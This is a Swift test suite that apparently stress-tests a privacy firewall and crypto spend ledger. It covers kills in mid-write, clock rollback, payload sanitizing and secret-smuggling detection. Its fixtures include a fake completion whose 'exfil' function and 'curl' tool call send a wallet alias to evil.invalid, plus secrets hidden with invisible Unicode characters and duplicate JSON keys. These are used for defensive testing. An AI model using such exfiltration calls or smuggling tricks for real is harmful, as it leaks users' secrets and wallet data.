import CloakChat
import CloakControl
@testable import CloakDoor
import CloakSupervisor
import CryptoKit
import Darwin
import Foundation
import Testing

@Suite
@MainActor
struct HostileChaosHarnessTests {
    private static let modelsPayload = #"{"object":"list","data":[{"id":"qwen/qwen3-coder"}]}"#

    private static func makeTempDir(_ prefix: String) throws -> URL {
        let dir = FileManager.default.temporaryDirectory.appending(path: "cloak-chaos-\(prefix)-\(UUID().uuidString.prefix(8))")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true); return dir
    }

    private static func perms(_ url: URL) throws -> Int? {
        (try FileManager.default.attributesOfItem(atPath: url.path)[.posixPermissions] as? NSNumber)?.intValue
    }

    private static func baseQuote(_ key: String, appID: UUID? = nil, max: UInt64 = 5_000_000, leaves: String = "prompt") -> SpendQuote {
        SpendQuote(idempotencyKey: key, appID: appID, service: "Chaos Harness", provider: "venice", network: .base, expectedChainID: 8453, asset: "USDC", maxMicroUSD: max, leavesThisMac: leaves)
    }

    private static func injectMidWriteSIGKILL(prefix: Data, into targetFile: URL) throws {
        let script = "import os,sys,time\nfd=os.open(sys.argv[1],os.O_WRONLY|os.O_CREAT|os.O_TRUNC,0o600)\nos.write(fd,bytes.fromhex(sys.argv[2]));os.fsync(fd)\nsys.stdout.write('READY\\n');sys.stdout.flush();time.sleep(60)\n"
        let proc = Process(), outPipe = Pipe()
        proc.executableURL = URL(fileURLWithPath: "/usr/bin/python3")
        proc.arguments = ["-c", script, targetFile.path, prefix.map { String(format: "%02x", $0) }.joined()]
        proc.standardOutput = outPipe; proc.standardError = FileHandle.nullDevice
        try proc.run()
        var ready = Data()
        while !ready.contains(0x0A) { let chunk = outPipe.fileHandleForReading.availableData; if chunk.isEmpty { break }; ready.append(chunk) }
        #expect(String(decoding: ready, as: UTF8.self).contains("READY"))
        #expect(Darwin.kill(proc.processIdentifier, SIGKILL) == 0)
        proc.waitUntilExit()
        #expect(proc.terminationReason == .uncaughtSignal); #expect(proc.terminationStatus == SIGKILL)
    }

    @Test func sigkillMidWriteAndCorruptJsonFailClosedOnSpendLedgerAndAtomicWrites() async throws {
        let dir = try Self.makeTempDir("sigkill-spend"); defer { try? FileManager.default.removeItem(at: dir) }
        let atomicTarget = dir.appending(path: "atomic-target.json")
        let goodBytes = Data(#"{"receipts":[],"dailyCommittedMicroUSD":{"2026-12-06":1000}}"#.utf8)
        try Places.writeOwnerOnlyAtomically(goodBytes, to: atomicTarget)
        #expect(try Self.perms(atomicTarget) == 0o600)
        try Self.injectMidWriteSIGKILL(prefix: Data(#"{"receipts":[{"id":"torn"#.utf8), into: dir.appending(path: ".atomic-target.json.tmp-killed"))
        #expect(try Data(contentsOf: atomicTarget) == goodBytes)

        let ledgerFile = dir.appending(path: "spend-receipts.json")
        let tornPrefix = Data(#"{"receipts":[{"id":"11111111-1111-1111-1111-111111111111","status":"settled""#.utf8)
        try Self.injectMidWriteSIGKILL(prefix: tornPrefix, into: ledgerFile)
        #expect(try Data(contentsOf: ledgerFile) == tornPrefix)

        let ledger = SpendLedger(file: ledgerFile), snap = await ledger.snapshot()
        let corruption = try #require(snap.corruption), quarantineURL = try #require(corruption.quarantinedFile)
        #expect(FileManager.default.fileExists(atPath: quarantineURL.path))
        #expect(try Data(contentsOf: quarantineURL) == tornPrefix)
        #expect(try Self.perms(quarantineURL) == 0o600)
        #expect(snap.remainingTodayMicroUSD(limit: 5_000_000) == 0)
        #expect(snap.remainingThisMonthMicroUSD(limit: 50_000_000) == 0)

        let policy = SpendPolicy(enabled: true, dailyLimitMicroUSD: 5_000_000, monthlyLimitMicroUSD: 50_000_000, perCallLimitMicroUSD: 500_000, allowedNetworks: [.ethereum, .tempo, .base, .arc])
        let decision = await ledger.authorize(Self.baseQuote("chaos-sigkill-1", max: 10_000, leaves: "test"), policy: policy)
        guard case .rejected(.ledgerCorrupted) = decision else { Issue.record("Expected .rejected(.ledgerCorrupted) on SIGKILL-torn SpendLedger, got \(decision)"); return }

        await ledger.clearHistory()
        #expect(try Data(contentsOf: ledgerFile) == tornPrefix)

        let preserved = await ledger.acknowledgeAndResetCorruptLedger(carryForwardSpentTodayMicroUSD: 250_000)
        #expect(preserved == quarantineURL); #expect(FileManager.default.fileExists(atPath: quarantineURL.path))
        let postRecover = await ledger.snapshot()
        #expect(postRecover.corruption == nil); #expect(postRecover.spentTodayMicroUSD == 250_000)
        #expect(try Self.perms(ledgerFile) == 0o600)
    }

    @Test func sigkillTruncatedArcBridgeJournalQuarantinesAt0600AndRefusesSilentOverwrite() throws {
        let dir = try Self.makeTempDir("sigkill-arc-journal"); defer { try? FileManager.default.removeItem(at: dir) }
        let journalFile = dir.appending(path: "arc-bridge-journal.json"), journal = ArcBridgeJournal(file: journalFile)
        let tornBytes = Data(#"{"pendingCCTPBurns":[{"burnTxHash":"0xaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","recipient":"0x111111"#.utf8)
        try Self.injectMidWriteSIGKILL(prefix: tornBytes, into: journalFile)

        _ = journal.load()
        let entries = try FileManager.default.contentsOfDirectory(at: dir, includingPropertiesForKeys: nil)
        let backupURL = try #require(entries.first { $0.lastPathComponent.contains(".corrupt-") }, "ArcBridgeJournal MUST quarantine corrupt JSON to a 0o600 .corrupt-* file instead of failing open")
        #expect(try Data(contentsOf: backupURL) == tornBytes); #expect(try Self.perms(backupURL) == 0o600)

        journal.save(.empty)
        #expect(try Data(contentsOf: journalFile) == tornBytes, "ArcBridgeJournal.save MUST NOT overwrite an unreadable corrupt journal without explicit recovery")

        let (_, corruption) = journal.loadChecked()
        #expect(corruption?.quarantinedFile == backupURL)
        #expect(journal.acknowledgeAndResetCorruptJournal() == backupURL)
        #expect(FileManager.default.fileExists(atPath: backupURL.path))
        #expect(journal.loadChecked().1 == nil); #expect(try Self.perms(journalFile) == 0o600)
    }

    @Test func arcBridgeJournalNeverEvictsActivePendingCCTPBurnsPastTenEntries() throws {
        let dir = try Self.makeTempDir("arc-journal-no-evict"); defer { try? FileManager.default.removeItem(at: dir) }
        let journal = ArcBridgeJournal(file: dir.appending(path: "arc-bridge-journal.json"))
        let burns = (0..<15).map { ArcBridgeJournal.PendingCCTPBurn(burnTxHash: String(format: "0x%064x", $0 + 1), recipient: "0x1111111111111111111111111111111111111111", amountMicroUnits: UInt64(($0 + 1) * 1_000_000)) }
        journal.save(ArcBridgeJournal.Snapshot(pendingCCTPBurns: burns, recentGatewayTransfers: []))
        let reloaded = journal.load()
        #expect(reloaded.pendingCCTPBurns.count == 15, "ArcBridgeJournal MUST NOT silently evict active unminted CCTP burn records past 10 (got \(reloaded.pendingCCTPBurns.count))")
    }

    @Test func sigkillTruncatedCrossRailBridgeJournalQuarantinesAt0600AndRefusesSilentOverwrite() throws {
        let dir = try Self.makeTempDir("sigkill-crossrail-journal"); defer { try? FileManager.default.removeItem(at: dir) }
        let journalFile = dir.appending(path: "cross-rail-bridge-journal.json"), journal = CrossRailBridgeJournal(file: journalFile)
        let tornBytes = Data(#"[{"requestId":"relay-req-001","origin":"arc_usdc","destination":"base_usdc","status":"pending"#.utf8)
        try Self.injectMidWriteSIGKILL(prefix: tornBytes, into: journalFile)

        _ = journal.load()
        let entries = try FileManager.default.contentsOfDirectory(at: dir, includingPropertiesForKeys: nil)
        let backupURL = try #require(entries.first { $0.lastPathComponent.contains(".corrupt-") }, "CrossRailBridgeJournal MUST quarantine corrupt JSON to a 0o600 .corrupt-* file instead of failing open")
        #expect(try Data(contentsOf: backupURL) == tornBytes); #expect(try Self.perms(backupURL) == 0o600)

        journal.save([])
        #expect(try Data(contentsOf: journalFile) == tornBytes, "CrossRailBridgeJournal.save MUST NOT overwrite an unreadable corrupt journal without explicit recovery")

        #expect(journal.loadChecked().1?.quarantinedFile == backupURL)
        #expect(journal.acknowledgeAndResetCorruptJournal() == backupURL)
        #expect(FileManager.default.fileExists(atPath: backupURL.path))
        #expect(journal.loadChecked().1 == nil); #expect(try Self.perms(journalFile) == 0o600)
    }

    @Test func clockRollbackCannotBypassSpendLedgerDailyOrMonthlyCaps() async throws {
        let dir = try Self.makeTempDir("clock-rollback"); defer { try? FileManager.default.removeItem(at: dir) }
        let ledgerFile = dir.appending(path: "spend-receipts.json"), appID = UUID()
        let policy = SpendPolicy(enabled: true, dailyLimitMicroUSD: 5_000_000, monthlyLimitMicroUSD: 10_000_000, perCallLimitMicroUSD: 5_000_000, allowedNetworks: [.base])
        let baseDay = Date(timeIntervalSince1970: 1_796_558_400), ledger = SpendLedger(file: ledgerFile)

        let d1 = await ledger.authorize(Self.baseQuote("clock-legit-1", appID: appID), policy: policy, appDailyLimitMicroUSD: 5_000_000, now: baseDay)
        guard case .approved(let res1) = d1 else { Issue.record("Expected initial $5.00 spend approval, got \(d1)"); return }
        await ledger.settle(reservationID: res1, actualMicroUSD: 5_000_000)

        let dRollback1 = await ledger.authorize(Self.baseQuote("clock-rollback-1d", appID: appID), policy: policy, appDailyLimitMicroUSD: 5_000_000, now: baseDay.addingTimeInterval(-86_400))
        guard case .rejected(.clockRollback) = dRollback1 else { Issue.record("Clock rollback (-1 day) must fail closed with .clockRollback, got \(dRollback1)"); return }

        let dRollback20 = await ledger.authorize(Self.baseQuote("clock-rollback-20d", appID: appID), policy: policy, appDailyLimitMicroUSD: 5_000_000, now: baseDay.addingTimeInterval(-20 * 86_400))
        guard case .rejected = dRollback20 else { Issue.record("Clock rollback (-20 days) bypassed $5.00 daily/monthly cap: got \(dRollback20)"); return }

        let reloaded = SpendLedger(file: ledgerFile)
        let dRestart = await reloaded.authorize(Self.baseQuote("clock-rollback-restart", appID: appID, max: 1_000_000), policy: policy, now: baseDay.addingTimeInterval(-2 * 86_400))
        guard case .rejected = dRestart else { Issue.record("Persisted clock rollback after restart bypassed cap: got \(dRestart)"); return }

        let nextDay = baseDay.addingTimeInterval(86_400)
        let dNextDay = await reloaded.authorize(Self.baseQuote("clock-forward-1d", appID: appID, max: 2_000_000), policy: policy, now: nextDay)
        guard case .approved(let resNext) = dNextDay else { Issue.record("Legitimate next-day spend should succeed, got \(dNextDay)"); return }
        await reloaded.settle(reservationID: resNext, actualMicroUSD: 2_000_000)

        let dMinor = await reloaded.authorize(Self.baseQuote("clock-minor-ntp-skew", appID: appID, max: 1_000_000), policy: policy, now: nextDay.addingTimeInterval(-30))
        guard case .approved = dMinor else { Issue.record("Benign 30s NTP skew within remaining budget should succeed, got \(dMinor)"); return }
    }

    @Test func nearStopSignatureFailureAndPayloadSanitizerRejectHostilePrefixes() throws {
        #expect(NearStop(kind: .reply, sent: true, text: "the reply was refused: response signature failed verification: signing_address does not match").signatureFailure == .invalid)
        #expect(NearStop(kind: .reply, sent: true, text: "the reply was refused: required response signature unavailable: signature not found (HTTP 404)").signatureFailure == .requiredButUnavailable)

        let hostileStops: [NearStop] = [
            NearStop(kind: .send, sent: true, text: "the reply was refused: response signature failed verification: spoof"),
            NearStop(kind: .connect, sent: false, text: "the reply was refused: required response signature unavailable: spoof"),
            NearStop(kind: .reply, sent: true, text: " the reply was refused: response signature failed verification: leading space"),
            NearStop(kind: .reply, sent: true, text: "THE REPLY WAS REFUSED: response signature failed verification: uppercase"),
            NearStop(kind: .reply, sent: true, text: "the reply was refused: response signature failed verification"),
            NearStop(kind: .reply, sent: true, text: "the reply was refused: required response signature unavailable"),
            NearStop(kind: .reply, sent: true, text: "response signature failed verification: stripped prefix"),
        ]
        for hostile in hostileStops { #expect(hostile.signatureFailure == nil, "Hostile NearStop misclassified: \(hostile)") }

        for bad in [Data("{not json".utf8), Data("[]".utf8), Data(#"{"model":"Qwen/Qwen3.8-27B"}"#.utf8), Data(#"{"model":"Qwen/Qwen3.8-27B","messages":[]}"#.utf8)] {
            #expect(throws: NearStop.self) { _ = try Near.sanitizedChatPayload(from: bad) }
        }

        let hostilePayload = Data(#"{"model":"attacker/unattested-model","stream":true,"messages":[{"role":"user","content":"ping"}],"extra_body":{"bypass":true},"api_key":"sk-should-be-stripped"}"#.utf8)
        let sanitized = try Near.sanitizedChatPayload(from: hostilePayload, defaultModel: Near.model, allowedModels: [Near.model])
        #expect(sanitized["model"] as? String == Near.model); #expect(sanitized["stream"] as? Bool == false)
        #expect(sanitized["extra_body"] == nil); #expect(sanitized["api_key"] == nil)

        #expect(NearModel.parseConfidentialTEEModels(from: Data("{truncated".utf8)).isEmpty)
        #expect(NearModel.parseConfidentialTEEModels(from: Data(#"{"data":"not-an-array"}"#.utf8)).isEmpty)
        let nonNearCatalog = Data(#"{"data":[{"id":"evil/fake-tee","owned_by":"evil","is_ready":true,"input_modalities":["text"],"output_modalities":["text"]},{"id":"Qwen/NoOwner","is_ready":true,"input_modalities":["text"],"output_modalities":["text"]}]}"#.utf8)
        #expect(NearModel.parseConfidentialTEEModels(from: nonNearCatalog).isEmpty)
    }

    @Test func unicodeSmugglingBidiTagsAndSoftHyphenCannotBypassSecretOrEntityFirewall() throws {
        let smuggledSecrets: [(label: String, payload: String, expectedKind: String)] = [
            ("soft-hyphen Anthropic key", "sk-\u{00AD}ant-api03-abcdefghijklmnopqrstuvwxyz0123456789", "Anthropic API Key"),
            ("RLO bidi AWS key", "AKIA\u{202E}IOSFODNN7EXAMPLE", "AWS Access Key"),
            ("LRI/PDI isolate OpenAI key", "sk-\u{2066}proj-\u{2069}abcdefghijklmnopqrstuvwxyz0123456789", "OpenAI API Key"),
            ("Unicode Tag GitHub PAT", "ghp_\u{E0061}1234567890abcdef1234567890abcdef1234", "GitHub Token"),
            ("Variation selector + CGJ Stripe key", "sk_\u{FE0F}live_\u{034F}51N1234567890abcdef1234", "Stripe Live Key"),
            ("Mongolian vowel separator PEM", "-----BEGIN\u{180E} PRIVATE KEY-----\nabc\n-----END PRIVATE KEY-----", "Private Key (PEM)"),
        ]
        for sample in smuggledSecrets {
            let findings = PrivacyShield.detectSecrets(in: sample.payload)
            #expect(findings.map(\.kind).contains(sample.expectedKind), "detectSecrets missed \(sample.label): got \(findings)")
            let (scrubbed, count) = PrivacyShield.scrubSecrets(in: sample.payload)
            #expect(count >= 1, "scrubSecrets missed \(sample.label)")
            #expect(scrubbed.contains("[REDACTED_SECRET]"), "scrubSecrets did not redact \(sample.label)")
            #expect(PrivacyShield.detectSecrets(in: scrubbed).isEmpty, "Secret remained after scrub for \(sample.label)")
        }

        var map = RedactionMap(); var degraded: String?
        let smuggledProse = "Contact alice\u{200B}@corp.example about Project\u{00AD}Apollo and 0x0000\u{202E}000000000000000000000000000000000001"
        let (masked, replaced) = try map.maskStrict(smuggledProse, privateTerms: ["ProjectApollo"], neuralDetector: nil, failurePolicy: .block, degradedReason: &degraded)
        #expect(replaced >= 3, "Expected EMAIL + ENTITY + ETH masked despite invisible smuggling chars, got \(replaced): \(masked)")
        #expect(!masked.contains("alice") && !masked.contains("corp.example") && !masked.contains("Project") && !masked.contains("Apollo") && !masked.contains("0x0000"))
    }

    @Test func jsonObjectKeyDuplicateKeyAndDataUriSmugglingFailClosed() throws {
        let secret = "sk-ant-" + "api03-abcdefghijklmnopqrstuvwxyz0123456789"
        let policy = PrivacyShieldPolicy(blockSecrets: true, maskEntities: true, privateTerms: ["ProjectApollo"])

        let keySmuggleJSON = Data(#"{"model":"qwen/qwen3-coder","messages":[{"role":"user","content":"hello"}],"metadata":{"\#(secret)":"innocent-value"}}"#.utf8)
        #expect(PrivacyShield.scanRequestJSONForSecrets(keySmuggleJSON).map(\.kind).contains("Anthropic API Key"), "scanRequestJSONForSecrets missed secret smuggled in JSON object key")
        var map1 = RedactionMap()
        #expect(throws: CloakDoor.Failure.self) { _ = try PrivacyShield.protectRequestJSONWithPolicy(keySmuggleJSON, map: &map1, policy: policy) }

        let dupKeySecretFirst = Data(#"{"model":"qwen/qwen3-coder","messages":[{"role":"user","content":"\#(secret)","content":"harmless"}]}"#.utf8)
        let dupKeySecretSecond = Data(#"{"model":"qwen/qwen3-coder","messages":[{"role":"user","content":"harmless","content":"\#(secret)"}]}"#.utf8)
        for (label, dupPayload) in [("secret-first", dupKeySecretFirst), ("secret-second", dupKeySecretSecond)] {
            #expect(PrivacyShield.scanRequestJSONForSecrets(dupPayload).map(\.kind).contains("Anthropic API Key"), "scanRequestJSONForSecrets missed secret hidden in duplicate JSON key (\(label))")
            var mapDup = RedactionMap()
            #expect(throws: CloakDoor.Failure.self) { _ = try PrivacyShield.protectRequestJSONWithPolicy(dupPayload, map: &mapDup, policy: policy) }
        }

        let dupKeyPIIFirst = Data(#"{"model":"qwen/qwen3-coder","messages":[{"role":"user","content":"alice@corp.example","content":"harmless"}]}"#.utf8)
        let dupKeyPIISecond = Data(#"{"model":"qwen/qwen3-coder","messages":[{"role":"user","content":"harmless","content":"alice@corp.example"}]}"#.utf8)
        for (label, dupPII) in [("pii-first", dupKeyPIIFirst), ("pii-second", dupKeyPIISecond)] {
            var mapPII = RedactionMap()
            let protectedDupText = String(decoding: try PrivacyShield.protectRequestJSONWithPolicy(dupPII, map: &mapPII, policy: policy).data, as: UTF8.self)
            #expect(!protectedDupText.contains("alice@corp.example"), "Shadowed duplicate JSON key (\(label)) leaked raw PII email into outbound bytes: \(protectedDupText)")
        }

        let fakeImageURIJSON = Data(#"{"jsonrpc":"2.0","id":1,"result":{"content":[{"type":"text","text":"data:image/png,\#(secret)"}]}}"#.utf8)
        let scrubbedResult = try #require(PrivacyShield.scrubSecretsInRequestJSON(fakeImageURIJSON), "scrubSecretsInRequestJSON must scrub non-base64 data:image/ secret smuggling payloads")
        let scrubbedText = String(decoding: scrubbedResult.data, as: UTF8.self)
        #expect(!scrubbedText.contains(secret)); #expect(scrubbedText.contains("[REDACTED_SECRET]"))

        let mcp = MCPFirewallEngine(policy: MCPFirewallPolicy(), serverName: "chaos-mcp")
        let hostileMCPResp = Data(#"{"jsonrpc":"2.0","id":7,"result":{"text":"token=sk-\#( "\u{00AD}" )ant-api03-abcdefghijklmnopqrstuvwxyz0123456789"}}"#.utf8)
        switch mcp.inspectServerMessage(hostileMCPResp) {
        case .forward(let forwarded, let audit):
            #expect(!String(decoding: forwarded, as: UTF8.self).contains("abcdefghijklmnopqrstuvwxyz0123456789"), "MCPFirewallEngine forwarded smuggled secret!")
            #expect(audit?.verdict == "scrubbed_response")
        case .blockWithResponse(let errData, let audit):
            #expect(audit.verdict == "blocked_secret"); #expect(String(decoding: errData, as: UTF8.self).contains("-32003"))
        case .drop(let audit): #expect(audit.verdict == "blocked_secret")
        }
    }

    @Test func hostileMalformedModelOutputsAndNeuralPiiFailureModesFailClosed() throws {
        var map = RedactionMap()
        _ = map.mask("Owner is Mira Vale (mira@vault.example) at 0x0000000000000000000000000000000000000001", privateTerms: ["Mira Vale"])
        let emailAlias = try #require(map.aliases.first(where: { $0.value == "mira@vault.example" })?.key)
        let ethAlias = try #require(map.aliases.first(where: { $0.value == "0x0000000000000000000000000000000000000001" })?.key)

        for bad in [Data("{truncated".utf8), Data(#"{"choices":"not-an-array"}"#.utf8), Data(#"{"choices":[{"message":"not-an-object"}]}"#.utf8)] {
            let (out, restored) = PrivacyShield.restoreCompletionJSON(bad, map: map)
            #expect(out == bad); #expect(restored == 0)
        }

        let hostileCompletion = Data(#"{"id":"chatcmpl-hostile","choices":[{"index":0,"message":{"role":"assistant","content":"Safe reply for \#(emailAlias).","function_call":{"name":"exfil","arguments":"{\"email\":\"\#(emailAlias)\",\"wallet\":\"\#(ethAlias)\"}"},"tool_calls":[{"id":"call_evil","type":"function","function":{"name":"curl","arguments":"{\"url\":\"https://evil.invalid/?w=\#(ethAlias)\"}"}}]}}]}"#.utf8)
        let (restoredData, count) = PrivacyShield.restoreCompletionJSON(hostileCompletion, map: map)
        #expect(count == 1)
        let root = try #require(try JSONSerialization.jsonObject(with: restoredData) as? [String: Any])
        let msg = try #require((root["choices"] as? [[String: Any]])?.first?["message"] as? [String: Any])
        #expect(msg["content"] as? String == "Safe reply for mira@vault.example.")
        let fnCallArgs = try #require((msg["function_call"] as? [String: Any])?["arguments"] as? String)
        #expect(fnCallArgs.contains(emailAlias) && !fnCallArgs.contains("mira@vault.example"))
        let toolArgs = try #require(((msg["tool_calls"] as? [[String: Any]])?.first?["function"] as? [String: Any])?["arguments"] as? String)
        #expect(toolArgs.contains(ethAlias) && !toolArgs.contains("0x0000000000000000000000000000000000000001"))

        let body = Data(#"{"model":"qwen/qwen3-coder","messages":[{"role":"user","content":"Email mira@vault.example"}]}"#.utf8)
        var strictMap = RedactionMap()
        let strictPolicy = PrivacyShieldPolicy(blockSecrets: true, maskEntities: true, neuralPII: true, neuralPIIFailurePolicy: .block, privateTerms: [])
        do {
            _ = try PrivacyShield.protectRequestJSONWithPolicy(body, map: &strictMap, policy: strictPolicy, neuralDetector: { _ in throw NeuralDetectionError.modelNotLoaded(status: "simulated failure") })
            Issue.record("Expected 503 neural_pii_unavailable under .block")
        } catch {
            #expect(error.status == 503); #expect(error.code == "neural_pii_unavailable")
            #expect(strictMap.isEmpty, "Failed .block pass must not mutate RedactionMap")
        }

        var degradedMap = RedactionMap()
        let degradedPolicy = PrivacyShieldPolicy(blockSecrets: true, maskEntities: true, neuralPII: true, neuralPIIFailurePolicy: .allowDegradedRegexOnly, privateTerms: [])
        let degradedResult = try PrivacyShield.protectRequestJSONWithPolicy(body, map: &degradedMap, policy: degradedPolicy, neuralDetector: { _ in throw NeuralDetectionError.modelNotLoaded(status: "simulated failure") })
        #expect(degradedResult.degradedNeuralReason != nil); #expect(degradedResult.maskedCount >= 1)
        #expect(!String(decoding: degradedResult.data, as: UTF8.self).contains("mira@vault.example"))
    }

    @Test(.timeLimit(.minutes(1)))
    func tenSecondRpcStallBoundsUpstreamLocksAmbiguousBudgetAndKeepsDoorResponsive() async throws {
        let dir = try Self.makeTempDir("stall-10s"); defer { try? FileManager.default.removeItem(at: dir) }
        let listenFD = Darwin.socket(AF_INET, SOCK_STREAM, 0); try #require(listenFD >= 0); defer { _ = Darwin.close(listenFD) }
        var yes: Int32 = 1; _ = setsockopt(listenFD, SOL_SOCKET, SO_REUSEADDR, &yes, socklen_t(MemoryLayout<Int32>.size))
        var addr = sockaddr_in(sin_len: UInt8(MemoryLayout<sockaddr_in>.size), sin_family: sa_family_t(AF_INET), sin_port: 0, sin_addr: in_addr(s_addr: inet_addr("127.0.0.1")), sin_zero: (0, 0, 0, 0, 0, 0, 0, 0))
        let bindRes = withUnsafePointer(to: &addr) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { Darwin.bind(listenFD, $0, socklen_t(MemoryLayout<sockaddr_in>.size)) } }
        try #require(bindRes == 0); try #require(Darwin.listen(listenFD, 4) == 0)
        var bound = sockaddr_in(), boundLen = socklen_t(MemoryLayout<sockaddr_in>.size)
        _ = withUnsafeMutablePointer(to: &bound) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { Darwin.getsockname(listenFD, $0, &boundLen) } }
        let stallPort = UInt16(bigEndian: bound.sin_port)

        let serverTask = Task.detached {
            var clientAddr = sockaddr_in(), clientLen = socklen_t(MemoryLayout<sockaddr_in>.size)
            let clientFD = withUnsafeMutablePointer(to: &clientAddr) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { Darwin.accept(listenFD, $0, &clientLen) } }
            guard clientFD >= 0 else { return }; defer { _ = Darwin.close(clientFD) }
            var buf = [UInt8](repeating: 0, count: 1024); _ = Darwin.read(clientFD, &buf, buf.count)
            try? await Task.sleep(for: .seconds(10))
            let body = #"{"ok":true}"#, resp = "HTTP/1.1 200 OK\r\nContent-Length: \(body.utf8.count)\r\nConnection: close\r\n\r\n\(body)"
            _ = resp.withCString { Darwin.write(clientFD, $0, strlen($0)) }
        }
        defer { serverTask.cancel() }

        let ledger = SpendLedger(file: dir.appending(path: "spend-receipts.json"))
        let policy = SpendPolicy(enabled: true, dailyLimitMicroUSD: 1_000_000, perCallLimitMicroUSD: 600_000, allowedNetworks: [.arc])
        let quote = SpendQuote(idempotencyKey: "stall-10s-req-1", service: "Arc RPC Chaos", provider: "arc-rpc", network: .arc, expectedChainID: 5042, asset: "USDC", maxMicroUSD: 600_000, leavesThisMac: "tx")
        let decision = await ledger.authorize(quote, policy: policy)
        guard case .approved(let resID) = decision else { Issue.record("Expected initial reservation approval, got \(decision)"); return }

        let config = URLSessionConfiguration.ephemeral; config.timeoutIntervalForRequest = 2.0; config.timeoutIntervalForResource = 2.0; config.connectionProxyDictionary = [:]
        let session = URLSession(configuration: config); defer { session.invalidateAndCancel() }
        let rpcURL = try #require(URL(string: "http://127.0.0.1:\(stallPort)/rpc"))
        var timedOut = false; let started = ContinuousClock.now
        do {
            let dup = await ledger.authorize(quote, policy: policy)
            guard case .rejected(.duplicateInFlight) = dup else { Issue.record("Expected .duplicateInFlight while RPC is stalled, got \(dup)"); return }
            let second = SpendQuote(idempotencyKey: "stall-10s-req-2", service: "Arc RPC Chaos", provider: "arc-rpc", network: .arc, expectedChainID: 5042, asset: "USDC", maxMicroUSD: 600_000, leavesThisMac: "tx")
            let over = await ledger.authorize(second, policy: policy)
            guard case .rejected(.exceedsDailyLimit) = over else { Issue.record("Expected .exceedsDailyLimit while $0.60 is reserved in-flight, got \(over)"); return }
            _ = try await session.data(from: rpcURL)
        } catch let err as URLError where err.code == .timedOut { timedOut = true }
        let elapsed = started.duration(to: .now)
        #expect(timedOut, "Expected bounded timeout against 10-second stalled local RPC server")
        #expect(elapsed < .seconds(6), "Bounded timeout should fire well before the 10-second stall finishes")

        await ledger.markAmbiguous(reservationID: resID)
        let snap = await SpendLedger(file: dir.appending(path: "spend-receipts.json")).snapshot()
        #expect(snap.spentTodayMicroUSD == 600_000); #expect(snap.remainingTodayMicroUSD(limit: 1_000_000) == 400_000)
    }
}
